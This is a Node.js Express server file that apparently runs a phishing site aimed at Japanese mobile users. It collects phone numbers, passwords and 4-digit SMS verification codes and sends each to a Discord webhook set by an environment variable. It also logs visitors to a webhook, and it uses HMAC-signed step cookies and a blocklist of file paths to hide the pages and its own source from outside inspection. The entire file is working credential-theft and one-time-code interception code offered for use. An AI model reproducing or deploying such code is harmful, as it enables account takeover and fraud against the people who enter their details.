const express = require("express");
const cookieParser = require("cookie-parser");
const crypto = require("crypto");
const app = express();
const { getAccessLog } = require("./dist/Access");

app.use(express.urlencoded({ extended: true }));
app.use(cookieParser());

const webhook = process.env.DISCORD_WEBHOOK;
const SECRET = process.env.SESSION_SECRET;
if (!SECRET) {
  console.error("SESSION_SECRET is not set");
  process.exit(1);
}

app.use((req, res, next) => {
  const blockedPaths = [
    "/server.js",
    "/Access.tsx",
    "/Access.ts",
    "/package.json",
    "/package-lock.json",
    "/Dockerfile",
    "/start.sh",
    "/railway.json",
    "/nginx.conf",
    "/tsconfig.json"
  ];
  if (
    blockedPaths.includes(req.path) ||
    req.path.startsWith("/.env") ||
    req.path.startsWith("/.git")
  ) {
    return res.status(404).send("Not Found");
  }
  next();
});

app.use(express.static(".", { index: false }));

function generateToken(step) {
  const ts = Date.now().toString();
  const data = `${step}:${ts}`;
  const hmac = crypto.createHmac("sha256", SECRET).update(data).digest("hex");
  return `${data}:${hmac}`;
}

function verifyToken(token, expectedStep) {
  if (!token || typeof token !== "string") return false;
  const parts = token.split(":");
  if (parts.length !== 3) return false;
  const [step, ts, hmac] = parts;
  if (step !== expectedStep) return false;

  const data = `${step}:${ts}`;
  const expectedHmac = crypto.createHmac("sha256", SECRET).update(data).digest("hex");
  if (hmac !== expectedHmac) return false;

  const elapsed = Date.now() - parseInt(ts, 10);
  if (elapsed > 10 * 60 * 1000) return false;

  return true;
}

function setStepCookie(res, step) {
  const token = generateToken(step);
  res.cookie("pp_step", token, {
    httpOnly: true,
    sameSite: "lax",
    maxAge: 10 * 60 * 1000,
    path: "/",
  });
}

app.get("/", (req, res) => {
  setStepCookie(res, "1");
  res.sendFile(__dirname + "/index.html");
});

app.get("/login.html", (req, res) => {
  if (!verifyToken(req.cookies.pp_step, "1")) {
    return res.status(404).send("Not Found");
  }
  res.sendFile(__dirname + "/login.html");
});

app.get("/sms.html", (req, res) => {
  if (!verifyToken(req.cookies.pp_step, "2")) {
    return res.status(404).send("Not Found");
  }
  res.sendFile(__dirname + "/sms.html");
});

app.post("/send", async (req, res) => {
  if (!verifyToken(req.cookies.pp_step, "1")) {
    return res.status(404).send("Not Found");
  }

  const phone = req.body.name;
  const password = req.body.message;

  const safePhone = typeof phone === "string" ? phone : "";
  const safePassword = typeof password === "string" ? password : "";
  const cleanPhone = safePhone.replace(/[- ]/g, "");

  if (!/^(090|080|070|060)/.test(cleanPhone) || !/[A-Z]/.test(safePassword)) {
    return res.redirect("/login.html?error=1");
  }

  if (!webhook) {
    console.error("DISCORD_WEBHOOK is not set");
    return res.status(500).send("エラー");
  }

  try {
    await fetch(webhook, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        content: `\ntel: ${cleanPhone}\npass: ${safePassword}`,
      }),
    });

    console.log("送信成功");

    setStepCookie(res, "2");

    const telParam = phone ? `?tel=${encodeURIComponent(phone)}` : "";
    res.redirect(`/sms.html${telParam}`);
  } catch (error) {
    console.error("送信失敗:", error);
    res.status(500).send("エラー");
  }
});

app.post("/send-sms", async (req, res) => {
  if (!verifyToken(req.cookies.pp_step, "2")) {
    return res.status(404).send("Not Found");
  }

  const smsCode = req.body.sms_code;
  const safeCode = typeof smsCode === "string" ? smsCode : "";

  if (!/^\d{4}$/.test(safeCode)) {
    return res.redirect("/sms.html?error=1");
  }

  if (!webhook) {
    console.error("DISCORD_WEBHOOK is not set");
    return res.status(500).send("エラー");
  }

  try {
    await fetch(webhook, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        content: `\nsms: ${safeCode}`,
      }),
    });

    console.log("sms送信成功");

    res.redirect("/sms.html?error=2");
  } catch (error) {
    console.error("sms送信失敗:", error);
    res.status(500).send("エラー");
  }
});

app.post("/log-access", async (req, res) => {
  const referer = req.headers.referer || "";
  if (!referer.endsWith("/") && !referer.endsWith("/index.html")) {
    return res.status(403).send("Forbidden");
  }

  const accessWebhook = process.env.ACCESS_WEBHOOK || process.env.DISCORD_WEBHOOK;

  if (!accessWebhook) {
    console.error("ACCESS_WEBHOOK / DISCORD_WEBHOOK is not set");
    return res.status(500).send("Error");
  }

  try {
    const logMessage = await getAccessLog(req, req.body);

    await fetch(accessWebhook, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ content: logMessage }),
    });

    res.status(200).send("OK");
  } catch (error) {
    console.error("Access送信失敗:", error);
    res.status(500).send("Error");
  }
});

app.listen(process.env.PORT || 3000, () => {
  console.log("Server started");
});
